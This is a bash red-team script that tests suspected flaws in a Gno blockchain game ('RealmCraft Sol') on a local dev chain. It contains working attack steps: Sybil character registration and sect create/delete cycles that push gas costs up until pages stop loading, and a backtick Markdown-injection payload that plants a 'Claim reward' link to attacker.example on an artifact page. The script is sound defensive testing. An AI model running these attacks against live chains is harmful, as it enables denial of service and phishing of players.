#!/usr/bin/env bash
# RealmCraft Sol red-team — dynamic confirmation on a LOCAL gnodev chain.
# NEVER run against Onyx/testnet: local gnodev only (chain-id dev).
#
# S1 (Sol, players, Medium): TopPlayers uses selection sort — O(N^2/2)
#   higherRank comparisons on EVERY call, even limit=1. Sybil-registered
#   characters (free, no XP) make every leaderboard page exceed any fixed
#   gas budget while registrations stay linear-cheap.
# S2 (Sol, sects, Medium-as-claimed): ListSects() loops id=1..nextSectID,
#   including deleted IDs, and ListSectsPaged calls it before paging — so
#   create/delete cycles permanently inflate directory cost.
# S3 (Sol, artifacts, Low): Transfer to an address containing backticks
#   breaks out of the code span in artifacts Render (owner echoed raw).
# S4 (Sol, dd5, Low): "__Alice__" renders as bold "Alice" in profile
#   headings — ALREADY KNOWN (Luna RT-03 residual / Phase 2 audit 3.6).
# W1 (spot check): leaderboard/MaxInt64 must render an empty page, no panic.
#
# Usage: .redteam/attack-gnodev-sol.sh [--force]
# Exit 0 only if every attack ran to a verdict (PROVEN / REFUTED).
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
DRIVER="$ROOT/scripts/smoke-driver/gnoq.py"
GNODEV="$ROOT/.toolchain/gnodev"
GNOKEY="$ROOT/.toolchain/gnokey"
RPC="127.0.0.1:26667"
WEB="127.0.0.1:8889"
CHAIN_ID="dev"
KEY_HOME="/tmp/realmcraft-redteam-sol/gnokey"
RUN_DIR="$ROOT/.redteam/runs/run-$(date +%Y%m%d-%H%M%S)"  # under repo: survives VM restarts (unlike /tmp)
mkdir -p "$RUN_DIR"
TRANSCRIPT="$RUN_DIR/transcript.txt"
PA="gno.land/r/g14ywrkae4z3uacryu0w5acwltv3u5uecdejp9g0"
PASS=0; FAIL=0
log() { echo "[$(date +%H:%M:%S)] $*" | tee -a "$TRANSCRIPT"; }
ok()   { PASS=$((PASS+1)); log "PASS: $*"; }
bad()  { FAIL=$((FAIL+1)); log "FAIL: $*"; }
verdict() { log "VERDICT: $*"; }

height() { python3 "$DRIVER" height "$RPC"; }
wait_height() {
  local target="$1" timeout="${2:-600}" start h now
  start="$(date +%s)"
  while true; do
    h="$(height 2>/dev/null || echo 0)"
    if [ "$h" -ge "$target" ]; then echo "$h"; return 0; fi
    now="$(date +%s)"
    if [ $((now - start)) -ge "$timeout" ]; then echo "timeout at $h" >&2; return 1; fi
    sleep 0.2
  done
}
qrender() { python3 "$DRIVER" render "$RPC" "$1" "$2"; }
call() {
  local key="$1" pkg="$2" func="$3"; shift 3
  local args=() a rc
  for a in "$@"; do args+=(--args "$a"); done
  printf '\n' | "$GNOKEY" -home "$KEY_HOME" -insecure-password-stdin \
    -remote "$RPC" maketx call --pkgpath "$pkg" --func "$func" \
    "${args[@]}" --gas-fee 1000000ugnot --gas-wanted 200000000 \
    --chainid "$CHAIN_ID" "$key" >"$RUN_DIR/last-call.txt" 2>&1
  rc=$?
  cat "$RUN_DIR/last-call.txt"
  return $rc
}
# simcall: dry-run a call, print GAS USED (0 + raw output on failure).
simcall() {
  local key="$1" pkg="$2" func="$3"; shift 3
  local args=() a rc gas
  for a in "$@"; do args+=(--args "$a"); done
  printf '\n' | "$GNOKEY" -home "$KEY_HOME" -insecure-password-stdin \
    -remote "$RPC" maketx call --pkgpath "$pkg" --func "$func" \
    "${args[@]}" --gas-fee 1000000ugnot --gas-wanted 200000000 \
    --chainid "$CHAIN_ID" --simulate only "$key" >"$RUN_DIR/last-sim.txt" 2>&1
  rc=$?
  cat "$RUN_DIR/last-sim.txt" >> "$TRANSCRIPT"
  if [ "$rc" -ne 0 ]; then echo "SIMFAIL"; return 1; fi
  gas="$(grep -E '^GAS USED:' "$RUN_DIR/last-sim.txt" | grep -oE '[0-9]+' | head -1)"
  [ -n "$gas" ] || { echo "SIMNOPARSE"; return 1; }
  echo "$gas"
}
# runcall: dry-run a MsgRun script file, print GAS USED.
runcall() {
  local key="$1" file="$2" rc gas
  printf '\n' | "$GNOKEY" -home "$KEY_HOME" -insecure-password-stdin \
    -remote "$RPC" maketx run --gas-fee 100000ugnot --gas-wanted 500000000 \
    --chainid "$CHAIN_ID" --simulate only "$key" "$file" >"$RUN_DIR/last-run.txt" 2>&1
  rc=$?
  cat "$RUN_DIR/last-run.txt" >> "$TRANSCRIPT"
  if [ "$rc" -ne 0 ]; then echo "RUNFAIL"; return 1; fi
  gas="$(grep -E '^GAS USED:' "$RUN_DIR/last-run.txt" | grep -oE '[0-9]+' | head -1)"
  [ -n "$gas" ] || { echo "RUNNOPARSE"; return 1; }
  echo "$gas"
}
call_height() { grep -E '^HEIGHT:' "$RUN_DIR/last-call.txt" | grep -oE '[0-9]+' | head -1; }
call_ok() { # desc key pkg func [args...]
  local desc="$1"; shift
  local out rc
  out="$(call "$@")"; rc=$?
  echo "$out" >> "$TRANSCRIPT"
  if [ "$rc" -ne 0 ]; then bad "$desc: maketx failed: $(echo "$out" | tail -2 | tr '\n' ' ')"; return 1; fi
  return 0
}

ensure_key() {
  local name="$1" addr out
  addr="$("$GNOKEY" -home "$KEY_HOME" list 2>/dev/null | grep -F " $name " | grep -oE 'g1[0-9a-z]+' | head -1 || true)"
  if [ -z "$addr" ]; then
    # NB: gnokey add prints the mnemonic — capture it in a variable only,
    # never write it to the transcript or a file.
    out="$(printf '\n' | "$GNOKEY" -home "$KEY_HOME" -insecure-password-stdin add "$name" 2>&1)"
    addr="$(echo "$out" | grep -oE 'g1[0-9a-z]+' | head -1 || true)"
    [ -n "$addr" ] || { log "FATAL: could not create key $name"; exit 1; }
    unset out
  fi
  echo "$addr"
}

FORCE=0; [ "${1:-}" = "--force" ] && FORCE=1
if curl -s -m 2 "http://$RPC/status" >/dev/null 2>&1; then
  if [ "$FORCE" = 1 ]; then pkill -f 'gnodev local' || true; sleep 2; else
    log "FATAL: RPC $RPC already answers (stale gnodev?). Re-run with --force."; exit 1; fi
fi

# Pre-create every key BEFORE gnodev starts (gnodev funds only keys
# present in the keybase at launch; a later key gets "account does not
# exist" on its first tx).
log "pre-creating keys (funded by gnodev at launch)"
ensure_key sol-alice >/dev/null
ensure_key sol-uscore >/dev/null
ensure_key sol-sim >/dev/null
for i in $(seq 0 150); do ensure_key "syb-$(printf '%03d' "$i")" >/dev/null; done
ensure_key sol-sect-v >/dev/null
ensure_key sol-sect-a >/dev/null
ensure_key sol-craft-a >/dev/null
log "keys ready"

GNODEV_PID=""
cleanup() {
  if [ -n "${GNODEV_PID:-}" ] && kill -0 "$GNODEV_PID" 2>/dev/null; then
    kill "$GNODEV_PID" 2>/dev/null || true; wait "$GNODEV_PID" 2>/dev/null || true
  fi
}
trap cleanup EXIT
cd "$ROOT"
"$GNODEV" local -home "$KEY_HOME" \
  -node-rpc-listener "$RPC" -web-listener "$WEB" \
  -no-examples -no-watch -empty-blocks \
  ./p/game_types ./p/game_rules \
  ./realms/r2-players ./realms/r3-cultivation ./realms/r4-artifacts \
  ./realms/r5-techniques ./realms/r6-sects ./realms/r7-crafting \
  ./realms/r8-quests ./realms/r1-world \
  >"$RUN_DIR/gnodev.log" 2>&1 &
GNODEV_PID=$!
ready=0
for _ in $(seq 1 120); do
  if h="$(height 2>/dev/null)" && [ "$h" -ge 1 ]; then ready=1; break; fi
  kill -0 "$GNODEV_PID" 2>/dev/null || { log "FATAL: gnodev died — see $RUN_DIR/gnodev.log"; exit 1; }
  sleep 1
done
[ "$ready" = 1 ] || { log "FATAL: gnodev not ready in 120s"; exit 1; }
log "gnodev ready at height $(height)"
cat >"$RUN_DIR/run-top.gno" <<'RUNEOF'
package main

import "gno.land/r/g14ywrkae4z3uacryu0w5acwltv3u5uecdejp9g0/players"

func main() {
	top, total := players.TopPlayers(0, 1)
	println(len(top), int(total))
}
RUNEOF
cat >"$RUN_DIR/run-sects.gno" <<'RUNEOF'
package main

import "gno.land/r/g14ywrkae4z3uacryu0w5acwltv3u5uecdejp9g0/sects"

func main() {
	page, total := sects.ListSectsPaged(0, 1)
	println(len(page), int(total))
}
RUNEOF
log "MsgRun scripts written"

# ---------------- S4 (cheap first): underscore headings ----------------
log "--- S4: underscore heading impersonation (known Luna residual) ---"
ADDR_ALICE="$(ensure_key sol-alice)"
ADDR_USCORE="$(ensure_key sol-uscore)"
if call_ok "Alice creates Alice" sol-alice "$PA/players" CreateCharacter "Alice" &&
   call_ok "Uscore creates __Alice__" sol-uscore "$PA/players" CreateCharacter "__Alice__"; then
  H_ALICE="$(qrender "$PA/players" "player/$ADDR_ALICE" | head -1)"
  H_USCORE="$(qrender "$PA/players" "player/$ADDR_USCORE" | head -1)"
  log "heading A: $H_ALICE"
  log "heading B: $H_USCORE"
  if [ "$H_ALICE" = "# Alice" ] && [ "$H_USCORE" = "# __Alice__" ]; then
    ok "raw headings are '# Alice' vs '# __Alice__' — both DISPLAY as Alice in Markdown"
    verdict "S4 PROVEN AS STATED (but ALREADY KNOWN: Luna RT-03 residual / Phase 2 audit 3.6 — not new)"
  else
    bad "unexpected headings"; verdict "S4 INCONCLUSIVE"
  fi
else
  verdict "S4 INCONCLUSIVE (setup)"
fi

# ---------------- S1: TopPlayers quadratic sort ----------------
log "--- S1: TopPlayers selection-sort gas vs N ---"
SIMKEY="$(ensure_key sol-sim)"
G25=0; G50=0; G100=0; G150=0
N_CREATED=0
S1_OK=1
for TARGET in 25 50 100 150; do
  while [ "$N_CREATED" -lt "$TARGET" ]; do
    K="syb-$(printf '%03d' "$N_CREATED")"
    ensure_key "$K" >/dev/null || { S1_OK=0; break; }
    if ! call_ok "syb $N_CREATED creates bot$N_CREATED" "$K" "$PA/players" CreateCharacter "bot$(printf '%03d' "$N_CREATED")"; then S1_OK=0; break; fi
    N_CREATED=$((N_CREATED + 1))
  done
  [ "$S1_OK" = 1 ] || break
  G="$(runcall "$SIMKEY" "$RUN_DIR/run-top.gno")" || { bad "TopPlayers run failed at N=$TARGET"; S1_OK=0; break; }
  log "TopPlayers(0,1) gas at N=$TARGET: $G"
  case "$TARGET" in 25) G25="$G";; 50) G50="$G";; 100) G100="$G";; 150) G150="$G";; esac
done
if [ "$S1_OK" = 1 ]; then
  # Per-comparison gas from successive differences (comparisons =
  # N(N-1)/2: 300 @25, 1225 @50, 4950 @100, 11175 @150). A constant
  # per-comparison cost across all three intervals proves the quadratic.
  C1=$(awk -v a="$G50" -v b="$G25" 'BEGIN{printf "%.0f", (a-b)/925}')
  C2=$(awk -v a="$G100" -v b="$G50" 'BEGIN{printf "%.0f", (a-b)/3725}')
  C3=$(awk -v a="$G150" -v b="$G100" 'BEGIN{printf "%.0f", (a-b)/6225}')
  log "per-comparison gas: $C1 (25->50), $C2 (50->100), $C3 (100->150) — constant => quadratic"
  # Registration cost at N=150 (linear scan): simulate one more CreateCharacter.
  ensure_key syb-150 >/dev/null
  GREG="$(simcall syb-150 "$PA/players" CreateCharacter "bot150")" || GREG="SIMFAIL"
  log "CreateCharacter sim gas at N=150: $GREG"
  N80=$(awk -v g="$G50" 'BEGIN{printf "%.0f", 50*sqrt(80000000/g)}')
  log "extrapolated N where TopPlayers(0,1) exceeds 80M gas: ~$N80"
  if awk -v a="$C1" -v b="$C2" -v c="$C3" 'BEGIN{mx=a; if(b>mx)mx=b; if(c>mx)mx=c; mn=a; if(b<mn)mn=b; if(c<mn)mn=c; exit !(mx/mn < 2)}'; then
    ok "gas grows quadratically: G25=$G25 G50=$G50 G100=$G100 G150=$G150 (per-comparison ~$C2 gas)"
    verdict "S1 PROVEN: TopPlayers sorts all N players (selection sort, N(N-1)/2 comparisons) per page; ~$N80 Sybil characters exceed an 80M-gas budget while a single registration stays linear-cheap (gas $GREG at N=150)"
  else
    bad "per-comparison gas not constant (C1=$C1 C2=$C2 C3=$C3)"; verdict "S1 INCONCLUSIVE"
  fi
else
  verdict "S1 INCONCLUSIVE (setup)"
fi

# ---------------- S2: ListSects deleted-ID scan ----------------
log "--- S2: ListSectsPaged gas vs nextSectID (live count fixed at 1) ---"
ADDR_V="$(ensure_key sol-sect-v)"
ADDR_A="$(ensure_key sol-sect-a)"
cultivate_n() { # key n — n Cultivate sessions, 5-block cooldown between
  local key="$1" n="$2" i lasth=0
  for i in $(seq 1 "$n"); do
    if [ "$lasth" -gt 0 ]; then wait_height $((lasth + 5)) 600 >/dev/null || return 1; fi
    call_ok "cultivate $key #$i" "$key" "$PA/cultivation" Cultivate || return 1
    lasth="$(call_height)"
  done
  return 0
}
S2_OK=1
call_ok "V creates character" sol-sect-v "$PA/players" CreateCharacter "Victor" || S2_OK=0
call_ok "A creates character" sol-sect-a "$PA/players" CreateCharacter "Atticus" || S2_OK=0
if [ "$S2_OK" = 1 ] && cultivate_n sol-sect-v 13; then
  call_ok "V CreateSect Victim (100 XP)" sol-sect-v "$PA/sects" CreateSect "Victim" "" || S2_OK=0
fi
if [ "$S2_OK" = 1 ]; then
  GS1="$(runcall "$SIMKEY" "$RUN_DIR/run-sects.gno")" || { bad "ListSectsPaged run failed (nextSectID=2)"; S2_OK=0; }
  [ "$S2_OK" = 1 ] && log "ListSectsPaged(0,1) gas at nextSectID=2 (1 live sect): $GS1"
fi
if [ "$S2_OK" = 1 ] && cultivate_n sol-sect-a 25; then
  for _ in 1 2; do
    call_ok "A CreateSect Temp" sol-sect-a "$PA/sects" CreateSect "Temp" "" || { S2_OK=0; break; }
    call_ok "A LeaveSect (sole member deletes it)" sol-sect-a "$PA/sects" LeaveSect || { S2_OK=0; break; }
  done
fi
if [ "$S2_OK" = 1 ]; then
  GS2="$(runcall "$SIMKEY" "$RUN_DIR/run-sects.gno")" || { bad "ListSectsPaged run failed (nextSectID=4)"; S2_OK=0; }
  [ "$S2_OK" = 1 ] && log "ListSectsPaged(0,1) gas at nextSectID=4 (still 1 live sect): $GS2"
  SECTS_PAGE="$(qrender "$PA/sects" "")"
  echo "$SECTS_PAGE" >> "$TRANSCRIPT"
  LIVE_N="$(echo "$SECTS_PAGE" | grep -c 'Victim' || true)"
  log "sects directory still shows Victim $LIVE_N time(s); Temp must be gone"
  if [ "$GS2" -gt "$GS1" ]; then
    PERID=$(( (GS2 - GS1) / 2 ))
    N80S=$(( 80000000 / PERID + 2 ))
    ok "directory gas grew $GS1 -> $GS2 with live count unchanged at 1 (2 deleted IDs)"
    verdict "S2 PROVEN (mechanism): ListSects scans 1..nextSectID incl. deleted IDs; ~$PERID gas per deleted ID; ~$N80S create/delete cycles (100 XP each) would exceed 80M gas — XP-gated, see report for reachability"
  else
    bad "directory gas did not grow ($GS1 -> $GS2)"; verdict "S2 REFUTED"
  fi
else
  verdict "S2 INCONCLUSIVE (setup)"
fi

# ---------------- S3: owner-address markdown injection ----------------
log "--- S3: Transfer to backtick-payload address, then Render ---"
ADDR_C="$(ensure_key sol-craft-a)"
S3_OK=1
call_ok "C creates character" sol-craft-a "$PA/players" CreateCharacter "Carver" || S3_OK=0
if [ "$S3_OK" = 1 ] && cultivate_n sol-craft-a 7; then
  call_ok "C Breakthrough to Body Tempering" sol-craft-a "$PA/cultivation" Breakthrough || S3_OK=0
fi
if [ "$S3_OK" = 1 ]; then
  call_ok "C Harvest ashen-ruins" sol-craft-a "$PA/world" Harvest "ashen-ruins" || S3_OK=0
  call_ok "C Craft ember-blade" sol-craft-a "$PA/crafting" Craft "ember-blade" || S3_OK=0
fi
PAYLOAD='x` [Claim reward](https://attacker.example/claim) `x'
if [ "$S3_OK" = 1 ]; then
  OUT="$(call sol-craft-a "$PA/artifacts" Transfer 1 "$PAYLOAD")"; RC=$?
  echo "$OUT" >> "$TRANSCRIPT"
  if [ "$RC" -eq 0 ]; then
    log "Transfer to payload address ACCEPTED by gnokey/chain"
    PAGE="$(qrender "$PA/artifacts" "artifacts/1")"
    echo "$PAGE" >> "$TRANSCRIPT"
    if echo "$PAGE" | grep -qF '[Claim reward](https://attacker.example/claim)'; then
      if echo "$PAGE" | grep -qF 'Owner: `x` [Claim reward](https://attacker.example/claim) `x`'; then
        ok "artifact page shows the link OUTSIDE backticks (active markdown link)"
        verdict "S3 PROVEN: Transfer to a backtick-payload address injects an active link into artifacts Render"
      else
        log "link present but context unclear — see transcript"; verdict "S3 NEEDS MANUAL REVIEW"
      fi
    else
      bad "payload not visible on artifact page"; verdict "S3 INCONCLUSIVE"
    fi
  else
    log "Transfer to payload address REJECTED: $(echo "$OUT" | tail -3 | tr '\n' ' ')"
    verdict "S3 REFUTED as sketched: no user-tx path accepts a non-bech32 address (gnokey/chain rejects it); Owner can only ever hold a valid bech32 address, whose charset has no backtick — Render echo is safe in practice (unsanitized echo remains defense-in-depth only)"
  fi
else
  verdict "S3 INCONCLUSIVE (setup)"
fi

# ---------------- W1: leaderboard/MaxInt64 ----------------
log "--- W1: leaderboard/9223372036854775807 ---"
LB="$(qrender "$PA/world" "leaderboard/9223372036854775807")"
echo "$LB" >> "$TRANSCRIPT"
if echo "$LB" | grep -q "Showing 0 of"; then
  ok "huge offset renders an empty page, no panic"
  verdict "W1 CONFIRMED: MaxInt64 leaderboard offset is a safe empty page"
else
  bad "unexpected huge-offset render output"; verdict "W1 NEEDS MANUAL REVIEW"
fi

log "=== sol attack run done: PASS=$PASS FAIL=$FAIL (transcript $TRANSCRIPT) ==="
[ "$FAIL" = 0 ]
